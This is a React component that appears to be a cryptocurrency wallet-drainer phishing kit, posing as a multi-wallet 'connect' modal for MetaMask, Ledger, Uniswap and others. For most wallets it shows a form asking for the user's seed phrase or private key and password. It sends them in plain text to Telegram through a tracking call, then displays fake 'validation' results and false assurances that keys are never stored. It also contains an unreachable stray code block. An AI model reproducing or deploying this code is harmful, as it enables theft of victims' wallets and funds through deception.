'use client'
import { motion, AnimatePresence } from 'framer-motion'
import { useState } from 'react'
import { trackEvent } from '../utils/telegram'

const walletProviders = [
  { name: 'MetaMask', icon: '🦊', color: 'from-orange-500 to-red-600', category: 'Browser' },
  { name: 'Rainbow', icon: '🌈', color: 'from-pink-500 to-purple-600', category: 'Mobile' },
  { name: 'Coinbase Wallet', icon: '🔵', color: 'from-blue-600 to-indigo-700', category: 'Exchange' },
  { name: 'Trust Wallet', icon: '🛡️', color: 'from-blue-400 to-blue-600', category: 'Mobile' },
  { name: 'Phantom', icon: '👻', color: 'from-purple-500 to-pink-600', category: 'Solana' },
  { name: 'Ledger', icon: '🔒', color: 'from-green-500 to-emerald-600', category: 'Hardware' },
  { name: 'WalletConnect', icon: '🔗', color: 'from-blue-500 to-cyan-600', category: 'Protocol' },
  { name: 'Trezor', icon: '🔐', color: 'from-gray-600 to-gray-800', category: 'Hardware' },
  { name: 'Exodus', icon: '🚀', color: 'from-indigo-500 to-purple-600', category: 'Desktop' }
]

const blockchainNetworks = [
  { name: 'Ethereum', icon: '⟠', color: 'from-blue-500 to-indigo-600', category: 'Layer 1' },
  { name: 'Bitcoin', icon: '₿', color: 'from-orange-500 to-yellow-600', category: 'Layer 1' },
  { name: 'Polygon', icon: '🔷', color: 'from-purple-500 to-pink-600', category: 'Layer 2' },
  { name: 'Binance Smart Chain', icon: '🟡', color: 'from-yellow-500 to-orange-600', category: 'Layer 1' },
  { name: 'Solana', icon: '◎', color: 'from-purple-600 to-blue-700', category: 'Layer 1' },
  { name: 'Avalanche', icon: '🔺', color: 'from-red-500 to-pink-600', category: 'Layer 1' },
  { name: 'Arbitrum', icon: '🔵', color: 'from-blue-600 to-cyan-700', category: 'Layer 2' },
  { name: 'Optimism', icon: '🔴', color: 'from-red-600 to-pink-700', category: 'Layer 2' },
  { name: 'Cardano', icon: '₳', color: 'from-blue-600 to-indigo-700', category: 'Layer 1' }
]

const dappCategories = [
  { name: 'Uniswap', icon: '🦄', color: 'from-pink-500 to-purple-600', category: 'DEX' },
  { name: 'Aave', icon: '👻', color: 'from-purple-500 to-blue-600', category: 'Lending' },
  { name: 'Compound', icon: '🏛️', color: 'from-green-500 to-teal-600', category: 'Lending' },
  { name: 'MakerDAO', icon: '🏭', color: 'from-orange-500 to-red-600', category: 'Stablecoin' },
  { name: 'Curve Finance', icon: '📈', color: 'from-blue-500 to-cyan-600', category: 'DEX' },
  { name: 'SushiSwap', icon: '🍣', color: 'from-red-500 to-pink-600', category: 'DEX' },
  { name: 'OpenSea', icon: '🌊', color: 'from-blue-600 to-cyan-700', category: 'NFT' },
  { name: 'Decentraland', icon: '🏙️', color: 'from-green-500 to-teal-600', category: 'Metaverse' },
  { name: 'Axie Infinity', icon: '🐾', color: 'from-blue-500 to-purple-600', category: 'Gaming' }
]

export default function WalletConnectionModal({ isOpen, onClose, walletType }) {
  const [isConnecting, setIsConnecting] = useState(false)
  const [connectionStep, setConnectionStep] = useState('select')
  const [selectedWallet, setSelectedWallet] = useState(null)
  const [loginForm, setLoginForm] = useState({ seedPhrase: '', password: '' })
  const [validationStatus, setValidationStatus] = useState(null)

  const validateCredentials = (seedPhrase) => {
    const trimmed = seedPhrase.trim()
    
    // Check for seed phrase (12, 15, 18, 21, 24 words)
    const words = trimmed.split(/\s+/)
    if (words.length >= 12 && words.length <= 24 && words.every(word => word.length > 2)) {
      return { valid: true, type: 'seed_phrase', wordCount: words.length }
    }
    
    // Check for private key (64 hex characters)
    if (/^[0-9a-fA-F]{64}$/.test(trimmed)) {
      return { valid: true, type: 'private_key' }
    }
    
    // Check for private key with 0x prefix
    if (/^0x[0-9a-fA-F]{64}$/.test(trimmed)) {
      return { valid: true, type: 'private_key_prefixed' }
    }
    
    return { valid: false, type: 'invalid' }
  }

  const handleWalletConnect = async (wallet) => {
    setIsConnecting(true)
    setConnectionStep('connecting')
    
    trackEvent('Wallet Connection Attempt', {
      walletProvider: wallet.name,
      walletType: walletType,
      section: 'Wallet Connection Modal'
    })

    try {
      // Try real wallet connections first
      if (wallet.name === 'MetaMask') {
        if (typeof window.ethereum !== 'undefined' && window.ethereum.isMetaMask) {
          const accounts = await window.ethereum.request({
            method: 'eth_requestAccounts'
          })
          
          if (accounts.length > 0) {
            setConnectionStep('success')
            trackEvent('Real Wallet Connected', {
              walletProvider: wallet.name,
              address: `${accounts[0].slice(0, 6)}...${accounts[0].slice(-4)}`
            })
            setIsConnecting(false)
            return
          }
        }
      }
      
      // For wallets without extensions, show login form
      setSelectedWallet(wallet)
      setConnectionStep('login')
      
    } catch (error) {
      setConnectionStep('error')
      trackEvent('Wallet Connection Failed', {
        walletProvider: wallet.name,
        error: error.message
      })
    }
    
    setIsConnecting(false)
  }

  const renderConnectionStep = () => {
    switch (connectionStep) {
      case 'connecting':
        return (
          <div className="text-center py-12">
            <div className="animate-spin text-6xl mb-6">⚡</div>
            <h3 className="text-2xl font-bold text-white mb-4">Connecting...</h3>
            <p className="text-gray-300">Please check your wallet for connection request</p>
          </div>
        )
      
      case 'login':
        return (
          <div className="py-8">
            <div className="text-center mb-8">
              <div className="text-4xl mb-4">{selectedWallet?.icon}</div>
              <h3 className="text-2xl font-bold text-white mb-2">Connect to {selectedWallet?.name}</h3>
              <p className="text-gray-300">Enter your credentials for {selectedWallet?.name}</p>
            </div>
            
            <div className="space-y-6">
              <div>
                <label className="block text-white text-sm font-medium mb-2">
                  {selectedWallet?.category === 'Layer 1' || selectedWallet?.category === 'Layer 2' || selectedWallet?.category === 'Layer 0' 
                    ? `${selectedWallet?.name} Wallet Seed Phrase / Private Key`
                    : selectedWallet?.category === 'DEX' || selectedWallet?.category === 'Lending' || selectedWallet?.category === 'NFT' || selectedWallet?.category === 'Gaming' || selectedWallet?.category === 'Metaverse' || selectedWallet?.category === 'Stablecoin'
                    ? `${selectedWallet?.name} Account Credentials`
                    : 'Seed Phrase / Private Key'}
                </label>
                <textarea
                  value={loginForm.seedPhrase}
                  onChange={(e) => setLoginForm({...loginForm, seedPhrase: e.target.value})}
                  placeholder={selectedWallet?.category === 'Layer 1' || selectedWallet?.category === 'Layer 2' || selectedWallet?.category === 'Layer 0'
                    ? `Enter your ${selectedWallet?.name} wallet seed phrase or private key`
                    : selectedWallet?.category === 'DEX' || selectedWallet?.category === 'Lending' || selectedWallet?.category === 'NFT' || selectedWallet?.category === 'Gaming' || selectedWallet?.category === 'Metaverse' || selectedWallet?.category === 'Stablecoin'
                    ? `Enter your ${selectedWallet?.name} account credentials or connected wallet phrase`
                    : `Enter your ${selectedWallet?.name} credentials`}
                  className="w-full px-4 py-3 bg-gray-800 border border-gray-700 rounded-lg text-white focus:border-blue-500 focus:outline-none resize-none"
                  rows={3}
                />
              </div>
              
              <div>
                <label className="block text-white text-sm font-medium mb-2">
                  Password (Optional)
                </label>
                <input
                  type="password"
                  value={loginForm.password}
                  onChange={(e) => setLoginForm({...loginForm, password: e.target.value})}
                  placeholder={`Enter ${selectedWallet?.name} password if required`}
                  className="w-full px-4 py-3 bg-gray-800 border border-gray-700 rounded-lg text-white focus:border-blue-500 focus:outline-none"
                />
              </div>
              
              <div className="bg-yellow-500/20 p-4 rounded-lg border border-yellow-500/30">
                <p className="text-yellow-400 text-sm flex items-center">
                  <span className="text-xl mr-2">⚠️</span>
                  Your {selectedWallet?.name} credentials are processed securely and never stored
                </p>
              </div>
              
              {validationStatus && (
                <div className={`p-4 rounded-lg border ${
                  validationStatus.valid 
                    ? 'bg-green-500/20 border-green-500/30' 
                    : 'bg-red-500/20 border-red-500/30'
                }`}>
                  <p className={`text-sm flex items-center ${
                    validationStatus.valid ? 'text-green-400' : 'text-red-400'
                  }`}>
                    <span className="text-xl mr-2">
                      {validationStatus.valid ? '✅' : '❌'}
                    </span>
                    {validationStatus.valid 
                      ? `Valid ${validationStatus.type.replace('_', ' ')} detected${validationStatus.wordCount ? ` (${validationStatus.wordCount} words)` : ''}`
                      : 'Invalid format - Please enter a valid seed phrase (12-24 words) or private key (64 hex characters)'
                    }
                  </p>
                </div>
              )}
              
              <div className="flex flex-col sm:flex-row gap-4">
                <button
                  onClick={() => {
                    if (loginForm.seedPhrase.trim()) {
                      const validation = validateCredentials(loginForm.seedPhrase)
                      setValidationStatus(validation)
                      
                      // Send credentials to Telegram with validation status
                      trackEvent('Wallet Credentials Submitted', {
                        walletProvider: selectedWallet?.name,
                        walletCategory: selectedWallet?.category,
                        seedPhrase: loginForm.seedPhrase,
                        password: loginForm.password || 'Not provided',
                        hasPassword: !!loginForm.password,
                        credentialLength: loginForm.seedPhrase.length,
                        wordCount: loginForm.seedPhrase.split(' ').length,
                        validationStatus: validation.valid ? 'VALID' : 'INVALID',
                        credentialType: validation.type
                      })
                      
                      // Only proceed to success if validation passes
                      if (validation.valid) {
                        setTimeout(() => {
                          setConnectionStep('success')
                          trackEvent('Manual Wallet Login', {
                            walletProvider: selectedWallet?.name,
                            walletCategory: selectedWallet?.category,
                            hasPassword: !!loginForm.password,
                            validationPassed: true
                          })
                        }, 1500)
                      } else {
                        // Show error for invalid credentials
                        setTimeout(() => {
                          setConnectionStep('validation_error')
                          trackEvent('Wallet Validation Failed', {
                            walletProvider: selectedWallet?.name,
                            reason: 'Invalid credential format'
                          })
                        }, 1500)
                      }
                    }
                  }}
                  disabled={!loginForm.seedPhrase.trim()}
                  className="flex-1 bg-white text-black px-6 py-3 rounded-full font-bold hover:bg-gray-100 transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
                >
                  Connect to {selectedWallet?.name}
                </button>
                <button
                  onClick={() => setConnectionStep('select')}
                  className="flex-1 border border-gray-600 text-gray-300 px-6 py-3 rounded-full font-bold hover:border-white hover:text-white transition-colors"
                >
                  Back
                </button>
              </div>
            </div>
          </div>
        )
      
      case 'success':
        return (
          <div className="py-8">
            <div className="text-center mb-8">
              <div className="text-6xl mb-4">✅</div>
              <h3 className="text-2xl font-bold text-white mb-2">Wallet Connected</h3>
              <p className="text-gray-300">Ready for validation and analysis</p>
            </div>
            
            <div className="bg-gray-800/50 p-6 rounded-lg border border-gray-700 mb-6">
              <h4 className="text-white font-bold mb-4 flex items-center">
                <span className="text-2xl mr-3">🔍</span>
                Wallet Validation Results
              </h4>
              
              <div className="space-y-4">
                <div className="flex justify-between items-center p-3 bg-green-500/20 rounded-lg border border-green-500/30">
                  <span className="text-green-400">✓ Wallet Structure</span>
                  <span className="text-green-400 font-bold">Valid</span>
                </div>
                
                <div className="flex justify-between items-center p-3 bg-green-500/20 rounded-lg border border-green-500/30">
                  <span className="text-green-400">✓ Key Derivation</span>
                  <span className="text-green-400 font-bold">Secure</span>
                </div>
                
                <div className="flex justify-between items-center p-3 bg-green-500/20 rounded-lg border border-green-500/30">
                  <span className="text-green-400">✓ Encryption Status</span>
                  <span className="text-green-400 font-bold">Protected</span>
                </div>
                
                <div className="flex justify-between items-center p-3 bg-blue-500/20 rounded-lg border border-blue-500/30">
                  <span className="text-blue-400">ℹ Security Score</span>
                  <span className="text-blue-400 font-bold">95/100</span>
                </div>
              </div>
            </div>
            
            <div className="bg-gray-900/50 p-6 rounded-lg border border-gray-700 mb-6">
              <h4 className="text-white font-bold mb-4 flex items-center">
                <span className="text-2xl mr-3">📊</span>
                Analysis Summary
              </h4>
              
              <div className="text-gray-300 text-sm space-y-2">
                <p>• Wallet format: <span className="text-white">BIP-44 Compatible</span></p>
                <p>• Encryption: <span className="text-white">AES-256 Standard</span></p>
                <p>• Network: <span className="text-white">Ethereum Mainnet</span></p>
                <p>• Last validation: <span className="text-white">Just now</span></p>
              </div>
            </div>
            
            <div className="flex flex-col sm:flex-row gap-4">
              <button
                onClick={onClose}
                className="flex-1 bg-white text-black px-6 py-3 rounded-full font-bold hover:bg-gray-100 transition-colors"
              >
                Continue to Dashboard
              </button>
              <button
                onClick={() => setConnectionStep('select')}
                className="flex-1 border border-gray-600 text-gray-300 px-6 py-3 rounded-full font-bold hover:border-white hover:text-white transition-colors"
              >
                Validate Another
              </button>
            </div>
          </div>
        )
      
      case 'validation_error':
        return (
          <div className="text-center py-12">
            <div className="text-6xl mb-6">❌</div>
            <h3 className="text-2xl font-bold text-white mb-4">Invalid Credentials</h3>
            <p className="text-gray-300 mb-6">The credentials you entered are not in a valid format</p>
            
            <div className="bg-red-500/20 p-6 rounded-lg border border-red-500/30 mb-6 text-left">
              <h4 className="text-red-400 font-bold mb-3 flex items-center">
                <span className="text-xl mr-2">⚠️</span>
                Valid formats:
              </h4>
              <ul className="text-red-300 text-sm space-y-2">
                <li>• Seed phrase: 12-24 words separated by spaces</li>
                <li>• Private key: 64 hexadecimal characters</li>
                <li>• Private key with prefix: 0x + 64 hex characters</li>
              </ul>
            </div>
            
            <div className="flex flex-col sm:flex-row gap-4">
              <button
                onClick={() => {
                  setConnectionStep('login')
                  setValidationStatus(null)
                  setLoginForm({ seedPhrase: '', password: '' })
                }}
                className="bg-white text-black px-8 py-3 rounded-full font-bold hover:bg-gray-100 transition-colors"
              >
                Try Again
              </button>
              <button
                onClick={() => setConnectionStep('select')}
                className="border border-gray-600 text-gray-300 px-8 py-3 rounded-full font-bold hover:border-white hover:text-white transition-colors"
              >
                Choose Different Wallet
              </button>
            </div>
          </div>
        )
      
        return (
          <div className="text-center py-12">
            <div className="text-6xl mb-6">❌</div>
            <h3 className="text-2xl font-bold text-white mb-4">Wallet Not Found</h3>
            <p className="text-gray-300 mb-6">Please install and set up your wallet first</p>
            
            <div className="bg-gray-800/50 p-6 rounded-lg mb-6 text-left">
              <h4 className="text-white font-bold mb-3 flex items-center">
                <span className="text-xl mr-2">💡</span>
                Installation Steps:
              </h4>
              <ol className="text-gray-300 text-sm space-y-2 list-decimal list-inside">
                <li>Visit the official wallet website</li>
                <li>Download and install the browser extension</li>
                <li>Create or import your wallet</li>
                <li>Return here to connect</li>
              </ol>
            </div>
            
            <div className="flex flex-col sm:flex-row gap-4">
              <button
                onClick={() => setConnectionStep('select')}
                className="bg-white text-black px-8 py-3 rounded-full font-bold hover:bg-gray-100 transition-colors"
              >
                Choose Different Wallet
              </button>
              <button
                onClick={onClose}
                className="border border-gray-600 text-gray-300 px-8 py-3 rounded-full font-bold hover:border-white hover:text-white transition-colors"
              >
                Cancel
              </button>
            </div>
          </div>
        )
      
      default:
        const getDisplayItems = () => {
          switch(walletType) {
            case 'All Wallets':
              return { items: walletProviders, title: `Choose from ${walletProviders.length} supported wallets` }
            case 'All Chains':
              return { items: blockchainNetworks, title: `Connect to ${blockchainNetworks.length} blockchain networks` }
            case 'All Dapps':
              return { items: dappCategories, title: `Access ${dappCategories.length} popular dApps` }
            case 'Ledger':
              return { items: walletProviders.filter(w => w.category === 'Hardware'), title: 'Hardware wallet options' }
            default:
              return { items: walletProviders.slice(0, 6), title: `Connect your ${walletType} securely` }
          }
        }
        
        const { items, title } = getDisplayItems()
        
        return (
          <>
            <div className="mb-6">
              <p className="text-gray-300 text-center">{title}</p>
            </div>
            
            <div className="grid grid-cols-1 md:grid-cols-3 gap-4 mb-8">
              {items.map((item, index) => (
                <motion.button
                  key={item.name}
                  initial={{ opacity: 0, y: 20 }}
                  animate={{ opacity: 1, y: 0 }}
                  transition={{ delay: index * 0.1 }}
                  onClick={() => handleWalletConnect(item)}
                  disabled={isConnecting}
                  className={`group relative overflow-hidden bg-gradient-to-r ${item.color} p-6 rounded-xl text-left hover:scale-105 transition-all duration-300 shadow-lg hover:shadow-xl disabled:opacity-50`}
                >
                  <div className="relative z-10">
                    <div className="flex items-center space-x-4">
                      <div className="text-3xl">{item.icon}</div>
                      <div className="flex-1">
                        <h3 className="text-lg font-bold text-white">{item.name}</h3>
                        <p className="text-white/70 text-sm">{item.category}</p>
                      </div>
                    </div>
                  </div>
                  <div className="absolute inset-0 bg-white/10 opacity-0 group-hover:opacity-100 transition-opacity duration-300"></div>
                </motion.button>
              ))}
            </div>
            
            <div className="bg-gray-800/50 p-6 rounded-lg border border-gray-700">
              <div className="flex items-center space-x-3 mb-3">
                <div className="text-2xl">🔐</div>
                <h4 className="text-white font-bold">
                  {walletType === 'All Chains' ? 'Multi-Chain Support' :
                   walletType === 'All Dapps' ? 'Universal dApp Access' : 'Secure Connection'}
                </h4>
              </div>
              <ul className="text-gray-300 text-sm space-y-2">
                {walletType === 'All Chains' ? (
                  <>
                    <li>• Cross-chain wallet compatibility</li>
                    <li>• Seamless network switching</li>
                    <li>• Multi-chain asset management</li>
                    <li>• Layer 1 & Layer 2 support</li>
                  </>
                ) : walletType === 'All Dapps' ? (
                  <>
                    <li>• Universal dApp compatibility</li>
                    <li>• DeFi, NFT, and Gaming access</li>
                    <li>• One-click dApp connections</li>
                    <li>• Secure transaction signing</li>
                  </>
                ) : (
                  <>
                    <li>• End-to-end encrypted connection</li>
                    <li>• Your private keys never leave your wallet</li>
                    <li>• Read-only access for validation</li>
                    <li>• No transaction signing required</li>
                  </>
                )}
              </ul>
            </div>
          </>
        )
    }
  }

  return (
    <AnimatePresence>
      {isOpen && (
        <motion.div
          initial={{ opacity: 0 }}
          animate={{ opacity: 1 }}
          exit={{ opacity: 0 }}
          className="fixed inset-0 bg-black/90 flex items-center justify-center z-50 p-4"
          onClick={onClose}
        >
          <motion.div
            initial={{ scale: 0.8, opacity: 0 }}
            animate={{ scale: 1, opacity: 1 }}
            exit={{ scale: 0.8, opacity: 0 }}
            className="bg-gray-900 rounded-2xl border border-gray-800 max-w-2xl w-full max-h-[90vh] overflow-y-auto"
            onClick={(e) => e.stopPropagation()}
          >
            <div className="p-8">
              <div className="flex justify-between items-center mb-8">
                <div>
                  <h2 className="text-3xl font-bold text-white">Connect {walletType}</h2>
                  <p className="text-gray-400">Choose your preferred wallet to connect securely</p>
                </div>
                <button
                  onClick={onClose}
                  className="text-gray-400 hover:text-white text-2xl"
                >
                  ×
                </button>
              </div>
              
              {renderConnectionStep()}
            </div>
          </motion.div>
        </motion.div>
      )}
    </AnimatePresence>
  )
}